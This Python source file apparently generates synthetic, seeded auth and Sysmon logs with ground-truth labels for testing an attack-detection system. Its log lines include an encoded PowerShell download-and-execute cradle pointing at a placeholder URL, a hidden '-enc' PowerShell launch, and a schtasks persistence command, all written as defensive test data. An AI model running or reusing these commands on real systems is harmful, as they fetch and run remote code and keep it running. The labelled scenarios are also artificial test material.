"""Deterministic synthetic scenarios with ground truth (used for tests and EFAI evaluation).

Each generator returns (log_bytes, truth). `truth["attack_lines"]` lists the 1-based line
numbers (matching raw_ref line numbers after ingestion) of events that belong to the attack,
with their role. All other lines are benign noise. Same seed -> byte-identical output.
IPs use RFC 5737 documentation ranges so nothing real is referenced.
"""
from __future__ import annotations

import base64
import json
import random
from datetime import UTC, datetime, timedelta

YEAR = 2026
BASE = datetime(YEAR, 3, 1, 9, 0, 0, tzinfo=UTC)


def _finalize(items: list[tuple[datetime, str, str | None]], truth: dict) -> tuple[bytes, dict]:
    """Sort by time, assign line numbers, and record which lines are attack events."""
    items = sorted(items, key=lambda x: x[0])
    attack = [{"line": i, "role": role} for i, (_, _, role) in enumerate(items, 1) if role]
    truth = {**truth, "total_lines": len(items), "attack_lines": attack,
             "benign_lines": len(items) - len(attack)}
    return ("\n".join(line for _, line, _ in items) + "\n").encode(), truth


def _syslog(dt: datetime, host: str, prog: str, pid: int, msg: str) -> str:
    return f"{dt:%b} {dt.day:2d} {dt:%H:%M:%S} {host} {prog}[{pid}]: {msg}"


def ssh_bruteforce(seed: int = 1, busy: int = 0) -> tuple[bytes, dict]:
    """Brute force from one external IP, success after repeated failures, then sudo.
    `busy` adds that many benign logins on the same host DURING the attack (incl. the
    compromised account's legitimate owner), to stress correlation. Default output is unchanged."""
    rng = random.Random(seed)
    host, attacker = "web01", "203.0.113.45"
    users = ["alice", "bob", "carol"]
    items: list[tuple[datetime, str, str | None]] = []

    for _ in range(40):  # benign logins from the internal network
        t = BASE + timedelta(seconds=rng.randint(0, 8 * 3600))
        u, ip = rng.choice(users), f"10.0.{rng.randint(0, 3)}.{rng.randint(2, 200)}"
        items.append((t, _syslog(t, host, "sshd", rng.randint(1000, 9999),
                                 f"Accepted publickey for {u} from {ip} port {rng.randint(40000, 60000)} ssh2"),
                      None))
    for _ in range(6):  # benign typos: isolated single failures (false-positive bait)
        t = BASE + timedelta(seconds=rng.randint(0, 8 * 3600))
        u, ip = rng.choice(users), f"10.0.{rng.randint(0, 3)}.{rng.randint(2, 200)}"
        items.append((t, _syslog(t, host, "sshd", rng.randint(1000, 9999),
                                 f"Failed password for {u} from {ip} port {rng.randint(40000, 60000)} ssh2"),
                      None))

    t0 = BASE + timedelta(hours=4, minutes=17)
    for n in range(25):
        t = t0 + timedelta(seconds=n * rng.randint(4, 8))
        guess = rng.choice(["root", "admin", "deploy", "test", "ubuntu"])
        inv = "invalid user " if guess in ("test", "ubuntu") else ""
        items.append((t, _syslog(t, host, "sshd", 5000 + n,
                                 f"Failed password for {inv}{guess} from {attacker} port {rng.randint(30000, 60000)} ssh2"),
                      "brute_force_failure"))
    t_ok = t0 + timedelta(minutes=4)
    items.append((t_ok, _syslog(t_ok, host, "sshd", 5100,
                                f"Accepted password for deploy from {attacker} port 41022 ssh2"),
                  "success_after_failures"))
    t_sudo = t_ok + timedelta(seconds=40)
    items.append((t_sudo, _syslog(t_sudo, host, "sudo", 5110,
                                  "deploy : TTY=pts/1 ; PWD=/home/deploy ; USER=root ; COMMAND=/bin/bash"),
                  "privilege_escalation"))

    if busy:
        brng = random.Random(seed * 7919 + 1)  # separate stream: busy=0 output stays identical
        for _ in range(busy):
            t = t0 + timedelta(seconds=brng.randint(-120, 400))
            u = brng.choice([*users, "deploy"])
            items.append((t, _syslog(
                t, host, "sshd", brng.randint(1000, 4999),
                f"Accepted publickey for {u} from 10.0.{brng.randint(0, 3)}.{brng.randint(2, 200)} "
                f"port {brng.randint(40000, 60000)} ssh2"), None))

    return _finalize(items, {
        "scenario_id": f"ssh_bruteforce_s{seed}" + (f"_busy{busy}" if busy else ""),
        "source": "linux_auth", "host": host,
        "attacker_ip": attacker, "compromised_user": "deploy",
        "description": "SSH brute force, successful login, sudo to root shell",
        "expected_detections": ["multiple_failed_logins", "success_after_failures",
                                "privilege_change"],
        "mitre": ["T1110", "T1078", "T1548"],
    })


def _sysmon(dt: datetime, host: str, user: str, event_id: int, **fields) -> str:
    return json.dumps({"EventID": event_id, "UtcTime": f"{dt:%Y-%m-%d %H:%M:%S}.000",
                       "Computer": host, "User": user, **fields})


def powershell_chain(seed: int = 1, busy: int = 0) -> tuple[bytes, dict]:
    """Office app spawns encoded PowerShell, drops a file, beacons out, persists via schtasks.
    `busy` adds that many ordinary events by the same user on the same host DURING the attack."""
    rng = random.Random(seed)
    host, user, c2 = "WS01", "CORP\\alice", "198.51.100.23"
    items: list[tuple[datetime, str, str | None]] = []
    benign = [
        ("explorer.exe", "chrome.exe", r"C:\Program Files\Google\Chrome\chrome.exe"),
        ("explorer.exe", "notepad.exe", r"C:\Windows\System32\notepad.exe"),
        ("services.exe", "svchost.exe", r"C:\Windows\System32\svchost.exe -k netsvcs"),
        ("explorer.exe", "WINWORD.EXE", r"C:\Program Files\Microsoft Office\WINWORD.EXE report.docx"),
    ]
    for _ in range(30):
        t = BASE + timedelta(seconds=rng.randint(0, 8 * 3600))
        parent, child, cmd = rng.choice(benign)
        items.append((t, _sysmon(t, host, user, 1, Image=rf"C:\Windows\{child}",
                                 ParentImage=rf"C:\Windows\{parent}", CommandLine=cmd,
                                 ProcessId=rng.randint(1000, 9000),
                                 ParentProcessId=rng.randint(100, 900)), None))
    for _ in range(10):  # benign HTTPS to known destinations
        t = BASE + timedelta(seconds=rng.randint(0, 8 * 3600))
        items.append((t, _sysmon(t, host, user, 3, Image=r"C:\Program Files\Google\Chrome\chrome.exe",
                                 ProcessId=rng.randint(1000, 9000), SourceIp="10.0.1.15",
                                 SourcePort=rng.randint(49152, 65000),
                                 DestinationIp=f"192.0.2.{rng.randint(1, 50)}",
                                 DestinationPort=443, Protocol="tcp"), None))

    t0 = BASE + timedelta(hours=5, minutes=2)
    payload = base64.b64encode("IEX (New-Object Net.WebClient).DownloadString('http://x')"
                               .encode("utf-16-le")).decode()
    items += [
        (t0, _sysmon(t0, host, user, 1, Image=r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
                     ParentImage=r"C:\Program Files\Microsoft Office\WINWORD.EXE",
                     CommandLine=f"powershell.exe -nop -w hidden -enc {payload}",
                     ProcessId=7001, ParentProcessId=6500), "suspicious_powershell"),
        (t0 + timedelta(seconds=3), _sysmon(
            t0 + timedelta(seconds=3), host, user, 3,
            Image=r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe", ProcessId=7001,
            SourceIp="10.0.1.15", SourcePort=50111, DestinationIp=c2, DestinationPort=443,
            Protocol="tcp"), "outbound_c2"),
        (t0 + timedelta(seconds=9), _sysmon(
            t0 + timedelta(seconds=9), host, user, 11,
            Image=r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe", ProcessId=7001,
            TargetFilename=r"C:\Users\Public\update.exe"), "payload_drop"),
        (t0 + timedelta(seconds=30), _sysmon(
            t0 + timedelta(seconds=30), host, user, 1, Image=r"C:\Windows\System32\schtasks.exe",
            ParentImage=r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
            CommandLine=r"schtasks /create /tn Updater /tr C:\Users\Public\update.exe /sc onlogon",
            ProcessId=7044, ParentProcessId=7001), "scheduled_task_persistence"),
    ]
    if busy:
        brng = random.Random(seed * 7919 + 1)
        for k in range(busy):
            t = t0 + timedelta(seconds=brng.randint(-120, 400))
            if k % 2:
                items.append((t, _sysmon(
                    t, host, user, 3, Image=r"C:\Program Files\Google\Chrome\chrome.exe",
                    ProcessId=brng.randint(1000, 6000), SourceIp="10.0.1.15",
                    SourcePort=brng.randint(49152, 65000),
                    DestinationIp=f"192.0.2.{brng.randint(1, 50)}", DestinationPort=443,
                    Protocol="tcp"), None))
            else:
                parent, child, cmd = brng.choice(benign)
                items.append((t, _sysmon(
                    t, host, user, 1, Image=rf"C:\Windows\{child}",
                    ParentImage=rf"C:\Windows\{parent}", CommandLine=cmd,
                    ProcessId=brng.randint(1000, 6000), ParentProcessId=brng.randint(100, 900)),
                    None))
    return _finalize(items, {
        "scenario_id": f"powershell_chain_s{seed}" + (f"_busy{busy}" if busy else ""),
        "source": "sysmon", "host": host,
        "compromised_user": user, "c2_ip": c2,
        "description": "Office spawns encoded PowerShell, C2 beacon, file drop, scheduled task",
        "expected_detections": ["suspicious_powershell", "unusual_process_execution",
                                "unusual_outbound_connection", "scheduled_task_creation"],
        "mitre": ["T1059.001", "T1071", "T1053.005"],
    })


SCENARIOS = {"ssh_bruteforce": (ssh_bruteforce, "log"), "powershell_chain": (powershell_chain, "jsonl")}
